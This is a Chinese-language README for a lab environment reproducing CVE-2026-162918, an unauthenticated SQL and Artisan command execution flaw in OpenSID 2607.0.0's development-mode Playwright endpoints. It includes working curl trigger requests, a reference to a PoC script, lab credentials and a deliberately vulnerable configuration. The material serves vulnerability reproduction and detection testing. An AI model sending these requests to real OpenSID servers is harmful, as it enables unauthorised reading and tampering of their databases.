# OpenSID 2607.0.0 漏洞复现环境（CVE-2026-162918）

本目录是 **OpenSID 2607.0.0**（上游 `OpenSID/OpenSID` tag `v2607.0.0`）的漏洞复现交付：
镜像里运行原版 OpenSID 2607.0.0（Apache + PHP 8.1.34，端口 80），同容器本机回环运行
MariaDB 11.8.10，已用上游 HTTP 安装器初始化数据库。本轮交付 1 个 CVE（PASS）：

| CVE | 类型 | 一句话 |
|---|---|---|
| CVE-2026-162918 | CWE-306 缺失认证 | development/testing 环境下 `PlaywrightController` 的 `/playwright/artisan`、`/playwright/query`、`/playwright/select`、`/playwright/user` 无任何认证/授权检查 → 未认证任意 Artisan 命令执行 + 任意 SQL 读写（可读取/篡改全库数据） |

> 本镜像**故意**运行一个开发模式（`CI_ENV=development`）下未认证即可执行任意 SQL / Artisan 命令的原版
> OpenSID，只用于本地漏洞复现/教学/检测验证，**严禁**放到公网或不可信网络。

## 1. 交付物

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约：镜像 digest、外部 tar 的 sha256/字节数、瘦身审计、CVE 条目 |
| `REPORT-CVE-2026-162918.md` | 漏洞复现报告（结论、前置条件、环境改动、证据、对照、边界） |
| `poc/cve-2026-162918.py` | 单文件 PoC（`python3` 直接运行，需 `REPRO_NONCE` 才带证据头） |
| `evidence/CVE-2026-162918.pcap` | 真实抓包（139 帧；sha256 见 `evidence/SHA256SUMS`） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和与抓包溯源 |
| `docs/CVE-2026-162918-nvd-candidates.md` | NVD / CVE.org 扩展检索候选与结果（本轮 selected=0） |
| 外部 tar | 放在交付目录之外，不在本目录内 |

## 2. 镜像、外部 tar 与瘦身审计

- 镜像 tag：`opensid:2607.0.0`（同一镜像 ID 另有带内部命名空间前缀的 tag，`docker images` 可见）
- 镜像 digest：`sha256:18c1cf8fa69132ccc581f3afa3fe750a56cc93798bde8ce60339db34763e06d1`
- role：`repro`
- 外部 tar：位于 `/home/wsl/chat/docker_tar`（交付目录之外的独立 tar 目录），
  sha256 `c049362cc6fe2f272ba85db52a0dc592c3601e8a2183ad646b47198057b7efd7`，
  字节数 `1248881664`（与 `MANIFEST.json` 的 `image.tar_sha256`/`image.tar_bytes` 一致）。
  校验以 MANIFEST 为准（不放 `.tar.sha256` 伴生文件；本 README 也不写 tar 文件名）：

```bash
cd /home/wsl/chat/docker_tar
sha256sum *.tar | grep c049362cc6fe2f27      # 应命中一行（sha256 与 MANIFEST 相同）
docker load -i /home/wsl/chat/docker_tar/*.tar   # 或只 load 匹配的那个 tar
docker images --format '{{.Repository}}:{{.Tag}} {{.ID}}' | grep '^opensid:2607.0.0 '
```

- 瘦身审计（`MANIFEST.json` 的 `image.slimming`）：`profile=repro-rebuild`，
  before 1318049857 字节 → after 1224557854 字节（约 -7.1%）；
  methods：`multi-stage-extension-build`、`apt-no-install-recommends`、`same-layer-apt-cleanup`、
  `drop-docs-man-locale`、`innodb-redo-log-shrink`。
  before 为朴素单阶段构建（含 apt recommends、编译依赖、缓存与文档），after 为多阶段最终镜像
  （仅复制编译好的扩展 `.so` 与 ini，运行时只装必要库；同层清理 apt lists/缓存/文档/man/locale；
  InnoDB redo log 由默认 96M 调为 16M）。
- 镜像内组件：`php:8.1.34-apache`（Debian trixie 基础）、扩展 `gd exif mysqli pdo_mysql tidy zip`
  （curl/fileinfo/iconv/json/mbstring/mysqlnd 基础镜像自带）、MariaDB 11.8.10、上游 OpenSID
  2607.0.0 源码（`vendor/` 已随上游发布）+ 已初始化的 `desa/` 与数据库（200 张表）。

## 3. 启动

```bash
# 默认启动
docker run -itdP --name opensid-repro opensid:2607.0.0
docker port opensid-repro 80/tcp     # -P 每次重建端口都变，必须现查
# 容器内端口：80（Apache HTTP）
```

- 容器 entrypoint 先在后台启动本机 MariaDB（`127.0.0.1:3306` / unix socket），就绪后再启动
  Apache；首次启动约 2-4 秒，期间请求可能 502/拒绝，稍等重试即可。
- 数据：MariaDB 数据目录 `/var/lib/mysql` 已在镜像内完成安装（200 张表）。未声明 `VOLUME`，
  容器删除即重置到镜像内初始状态。
- 默认凭据（lab，仅本地测试）：MySQL 库 `opensid`，用户 `opensid` / 口令 `opensid`；
  OpenSID 后台 `admin` / `SidAdmin#2026`（安装时设置；本漏洞不需要任何账号）。
- 无必需的环境变量覆盖项。

## 4. 一键验证

```bash
PORT=$(docker port opensid-repro 80/tcp | head -1 | sed 's/.*://')

# 可达性：首页与后台登录页
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/index.php/          # 200
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/index.php/siteman   # 200 登录页

# 对照：匿名访问后台路由应被重定向到登录
curl -sS --noproxy '*' -o /dev/null -D - http://127.0.0.1:$PORT/index.php/identitas_desa | head -3  # 307 -> siteman

# 触发：未认证任意 SQL 读取（不带任何 Cookie）
curl -sS --noproxy '*' -X POST http://127.0.0.1:$PORT/index.php/playwright/select \
  -H 'Content-Type: application/json' -d '{"query":"SELECT 1 AS ok"}'
# 预期：[{"ok":1}]

# 触发：未认证 Artisan 命令
curl -sS --noproxy '*' -X POST http://127.0.0.1:$PORT/index.php/playwright/artisan \
  -H 'Content-Type: application/json' -d '{"command":"list"}' | head -c 200
# 预期："OpenSID OpenSID (2607.0.0) ... Available commands: ..."

# 完整 PoC（含对照与读写 SQL/Artisan/用户表读取断言）
REPRO_NONCE=manual-check python3 poc/cve-2026-162918.py --target http://127.0.0.1:$PORT
# 末行应为 REPRO_VERDICT: PASS ...
```

抓包校验（`repro-verify.sh` 已在本交付中生成 `evidence/CVE-2026-162918.pcap`）：

```bash
bash /home/wsl/yixuan_skills/vul/kit/scripts/repro-verify.sh poc/cve-2026-162918.py \
  --target http://127.0.0.1:$PORT --cve CVE-2026-162918 --project . \
  --capture-port "$PORT" --iface lo --update-manifest --force
```

## 5. 已知现象与与上游的差异（重要）

- **环境门**：`PlaywrightController` 只在 `ENVIRONMENT` 为 `development`/`testing` 时可用；本镜像在
  Apache 配置里追加了 `SetEnv CI_ENV development`（上游 `htaccess.apache.txt` 文档化的开发设置）。
  公告称“项目自带 Docker 部署默认 CI_ENV=development”，但 v2607.0.0 仓库的 `bin/docker-compose.yml`
  与 `bin/Dockerfile` 实际并未设置 `CI_ENV`；本镜像按文档显式设置。production 模式下这些端点返回 404
  （已在报告 §6 作为对照实测）。
- **安装脚本一行修复**：v2607.0.0 的 `donjo-app/models/migrations/struktur_tabel/2023_12_22_015242_create_anjungan_table.php`
  在 `CREATE TABLE` 中生成非法 `AFTER` 子句，导致全新安装失败；镜像构建时按上游 v2607.0.1 的同一修复
  去掉 `->after('uuid')`。漏洞文件 `PlaywrightController.php` 与 `playwright.php` 路由未改动
  （`PlaywrightController.php` sha256 与上游 tag v2607.0.0 一致）。
- 安装完成后 `/index.php/install*` 返回 404（上游行为，`desa/` 已存在即禁用安装器）。
- 说明：`/playwright/user` 在未登录时返回 `null`，这是端点本身无认证但当前无会话用户，不代表漏洞无效。

## 6. 边界：这个环境不展示什么

- 只覆盖 OpenSID **2607.0.0**（development 配置）；未验证 production + `demo_mode=true` 组合
  （仅源码依据），未验证修复版本 v2607.0.1。
- 扩展检索 `NVD_SEARCH: OK found=4 selected=0 channel=api+cveorg keyword=opensid`：3 条候选
  CVE-2018-13040/13039/13038（OpenSID 18.06-pasca，2018 旧版）被策略过滤为 other-product，
  未复现；详见候选文档。
- 镜像内 MariaDB 与 Apache 同容器（非上游 `bin/docker-compose.yml` 的双容器编排），但应用配置、
  目录布局（`/var/www/html`）与安装流程与上游一致。

## 7. 安全声明

- 本镜像默认口令弱（数据库 `opensid`/`opensid`、后台 `admin`/`SidAdmin#2026`）、并开放未认证 SQL /
  Artisan 执行端点；**严禁暴露到公网或不可信网络**，仅限本机/隔离实验网使用。
- 默认 `docker run -P` 会把端口发布到宿主所有接口。

## 8. 状态表

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162918 | PASS | 139 | evidence/CVE-2026-162918.pcap | poc/cve-2026-162918.py | REPORT-CVE-2026-162918.md | unauth POST /index.php/playwright/select returned marker REPRO_MARKER_RV-8181a053a434b0415dfcbdaf; /playwright/query CREATE+INSERT+DROP succeeded; /playwright/artisan ran 'list' (OpenSID 2607.0.0); user table admin bcrypt hash readable; controls: admin route 307->siteman login, unknown route 404, GET query 404 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
